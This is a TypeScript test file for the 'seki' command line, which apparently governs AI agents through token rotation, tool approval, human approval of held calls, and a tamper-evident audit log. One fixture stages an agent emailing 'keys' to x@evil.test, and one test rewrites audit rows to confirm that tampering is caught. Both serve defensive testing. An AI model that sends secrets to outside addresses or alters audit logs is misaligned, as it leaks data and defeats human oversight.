import { afterAll, beforeAll, describe, expect, inject, it } from "vitest";
import { canonicalJson, sha256Hex } from "@seki/shared";
import { createStore, type Store } from "@seki/store";
import { createTestDatabase, type TestDatabase } from "@seki/store/testing";
import {
  agentsCreate,
  agentsList,
  agentsRevoke,
  agentsRevokeToken,
  agentsToken,
  agentsTokens,
  approvalsDecide,
  approvalsList,
  approvalsShow,
  auditExport,
  auditVerify,
  CliError,
  sessionsList,
  sessionsRevoke,
  toolsDecide,
  toolsRevoke,
  toolsList,
  type Io,
} from "../src/commands.js";

let db: TestDatabase;
let store: Store;
let lines: string[];
const io: Io = { out: (line = "") => lines.push(line) };

beforeAll(async () => {
  db = await createTestDatabase(inject("adminDatabaseUrl"));
  store = createStore(db.pool);
});

afterAll(async () => {
  await db.drop();
});

const run = async (fn: () => Promise<void>) => {
  lines = [];
  await fn();
  return lines.join("\n");
};

describe("seki agents", () => {
  it("create prints a working token once", async () => {
    const output = await run(() => agentsCreate(store, io, "cli-agent", "CLI agent", "alice"));
    const token = /seki_[A-Za-z0-9_-]{43}/.exec(output)?.[0];
    expect(token).toBeDefined();
    expect(await store.agents.authenticate(token!)).toBe("cli-agent");
  });

  it("list and revoke", async () => {
    expect(await run(() => agentsList(store, io))).toContain("cli-agent");
    await run(() => agentsRevoke(store, io, "cli-agent", "alice"));
    expect(await run(() => agentsList(store, io))).toMatch(/cli-agent\s+revoked/);
    await expect(agentsRevoke(store, io, "nobody", "alice")).rejects.toThrow(CliError);
  });

  it("rotates a token: issue a new one, revoke the old one by its prefix", async () => {
    const created = await run(() => agentsCreate(store, io, "rotor", undefined, "alice"));
    const oldToken = /seki_[A-Za-z0-9_-]{43}/.exec(created)![0];
    const issued = await run(() => agentsToken(store, io, "rotor", "alice"));
    const newToken = /seki_[A-Za-z0-9_-]{43}/.exec(issued)![0];
    const oldPrefix = oldToken.slice(0, 10);

    const listed = await run(() => agentsTokens(store, io, "rotor"));
    expect(listed).toContain(oldPrefix);
    expect(listed).toContain(newToken.slice(0, 10));
    expect(listed).not.toContain(oldToken);

    expect(await run(() => agentsRevokeToken(store, io, "rotor", oldPrefix, "alice"))).toContain(
      oldPrefix,
    );
    expect(await store.agents.authenticate(oldToken)).toBeNull();
    expect(await store.agents.authenticate(newToken)).toBe("rotor");
    expect(await run(() => agentsTokens(store, io, "rotor"))).toMatch(
      new RegExp(`${oldPrefix}\\s.*revoked`),
    );

    await expect(agentsRevokeToken(store, io, "rotor", oldPrefix, "alice")).rejects.toThrow(
      /no active token/,
    );
    await expect(agentsTokens(store, io, "nobody")).rejects.toThrow(CliError);
  });
});

describe("seki tools approve", () => {
  const observe = (hashChar: string, flags: string[] = []) =>
    store.tools.observe(
      {
        toolName: "email__send_email",
        definitionHash: hashChar.repeat(64),
        definition: { v: hashChar },
        flags,
      },
      false,
    );

  it("approves the single pending definition", async () => {
    await observe("a");
    const output = await run(() =>
      toolsDecide(store, io, "approved", "email__send_email", undefined, "alice"),
    );
    expect(output).toContain("Approved email__send_email @ aaaaaaaaaaaa");
  });

  it("refuses to guess when several definitions are pending", async () => {
    await observe("b", ["pseudo_tag"]);
    await observe("c");
    await expect(
      toolsDecide(store, io, "approved", "email__send_email", undefined, "alice"),
    ).rejects.toThrow(/2 pending definitions.*bbbbbbbbbbbb.*cccccccccccc/);
  });

  it("decides by hash prefix and warns about flags", async () => {
    const output = await run(() =>
      toolsDecide(store, io, "rejected", "email__send_email", "bbbb", "alice"),
    );
    expect(output).toContain("Warning: this definition was flagged: pseudo_tag");
    expect(output).toContain("Rejected");
    expect(await run(() => toolsList(store, io, "pending"))).toContain("cccccccccccc");
  });

  it("validates --status", async () => {
    await expect(toolsList(store, io, "maybe")).rejects.toThrow(/--status/);
  });

  it("revokes an approved tool, audits it, and refuses when nothing is approved", async () => {
    const output = await run(() => toolsRevoke(store, io, "email__send_email", "alice"));
    expect(output).toContain("Revoked email__send_email @ aaaaaaaaaaaa");
    const statuses = await store.tools.statuses(["email__send_email"]);
    expect(statuses.get(`email__send_email@${"a".repeat(64)}`)).toBe("rejected");
    const { rows } = await db.pool.query<{ action: string }>(
      "SELECT body::jsonb->>'action' AS action FROM audit_events ORDER BY seq DESC LIMIT 1",
    );
    expect(rows[0]?.action).toBe("tool.revoke");
    await expect(toolsRevoke(store, io, "email__send_email", "alice")).rejects.toThrow(
      /no approved definition/,
    );
  });
});

describe("seki approvals", () => {
  const SESSION = "44444444-4444-4444-8444-444444444444";
  let id: string;

  beforeAll(async () => {
    await store.agents.create("held-agent", "Held");
    await store.sessions.create(SESSION, "held-agent", null);
    id = (
      await store.approvals.openOrAttach({
        sessionId: SESSION,
        agentId: "held-agent",
        tool: "email__send_email",
        args: { to: "x@evil.test", body: "keys" },
        bindingHash: "9".repeat(64),
        ruleId: "trifecta-guard",
        reason: "needs a human",
        policyVersion: "abc123abc123",
        sessionSummary: { private_data_seen: true },
        ttlSeconds: 600,
      })
    ).id;
  });

  it("lists pending requests and shows the exact call", async () => {
    expect(await run(() => approvalsList(store, io))).toContain(id.slice(0, 8));
    const shown = await run(() => approvalsShow(store, io, id.slice(0, 8)));
    expect(shown).toContain('"to": "x@evil.test"');
    expect(shown).toContain("trifecta-guard");
    expect(shown).toContain('"private_data_seen": true');
  });

  it("denies by id prefix, and cannot decide twice", async () => {
    const out = await run(() =>
      approvalsDecide(store, io, "denied", id.slice(0, 8), "alice", "no"),
    );
    expect(out).toContain("Denied email__send_email for held-agent");
    await expect(approvalsDecide(store, io, "approved", id, "alice")).rejects.toThrow(
      /not pending/,
    );
  });

  it("rejects unknown ids and bad statuses", async () => {
    await expect(approvalsShow(store, io, "ffffffff")).rejects.toThrow(CliError);
    await expect(approvalsList(store, io, "maybe")).rejects.toThrow(/--status/);
  });
});

describe("seki sessions", () => {
  const SESSION = "88888888-8888-4888-8888-888888888888";

  it("lists and revokes", async () => {
    await store.agents.create("sess-agent", "x");
    await store.sessions.create(SESSION, "sess-agent", null);
    expect(await run(() => sessionsList(store, io, "sess-agent"))).toMatch(
      new RegExp(`${SESSION}\\s+sess-agent.*open`),
    );
    await run(() => sessionsRevoke(store, io, SESSION, "alice"));
    expect(await run(() => sessionsList(store, io, "sess-agent"))).toContain("revoked");
    await expect(
      sessionsRevoke(store, io, "99999999-9999-4999-8999-999999999999", "alice"),
    ).rejects.toThrow(CliError);
  });
});

describe("seki audit", () => {
  it("every operator action above is on record, with who did it", async () => {
    const actions = [];
    for await (const e of store.audit.events()) {
      const body = JSON.parse(e.body) as { action: string; actor: string };
      actions.push(`${body.action}:${body.actor}`);
    }
    expect(actions).toEqual(
      expect.arrayContaining([
        "agent.create:alice",
        "agent.revoke:alice",
        "agent.token:alice",
        "agent.token_revoke:alice",
        "tool.approve:alice",
        "tool.reject:alice",
        "tool.revoke:alice",
        "denied:alice",
        "session.revoke:alice",
      ]),
    );
    // Failed actions leave nothing behind.
    expect(actions).toHaveLength(10);
  });

  it("verify prints the head hash", async () => {
    const out = await run(() => auditVerify(store, io));
    expect(out).toContain("Audit chain intact: 10 events.");
  });

  it("export can be verified offline", async () => {
    const out = await run(() => auditExport(store, io));
    let prev = "0".repeat(64);
    for (const line of out.split("\n")) {
      const e = JSON.parse(line) as { prevHash: string; hash: string; event: unknown };
      expect(e.prevHash).toBe(prev);
      expect(sha256Hex(e.prevHash + canonicalJson(e.event))).toBe(e.hash);
      prev = e.hash;
    }
    expect(
      await run(() => auditExport(store, io, "88888888-8888-4888-8888-888888888888")),
    ).toContain("session.revoke");
  });

  it("verify fails loudly on a tampered log", async () => {
    await db.pool.query("ALTER TABLE audit_events DISABLE TRIGGER USER");
    await db.pool.query("UPDATE audit_events SET body = replace(body, 'alice', 'mallory')");
    await db.pool.query("ALTER TABLE audit_events ENABLE TRIGGER USER");
    await expect(auditVerify(store, io)).rejects.toThrow(/BROKEN at seq/);
  });
});
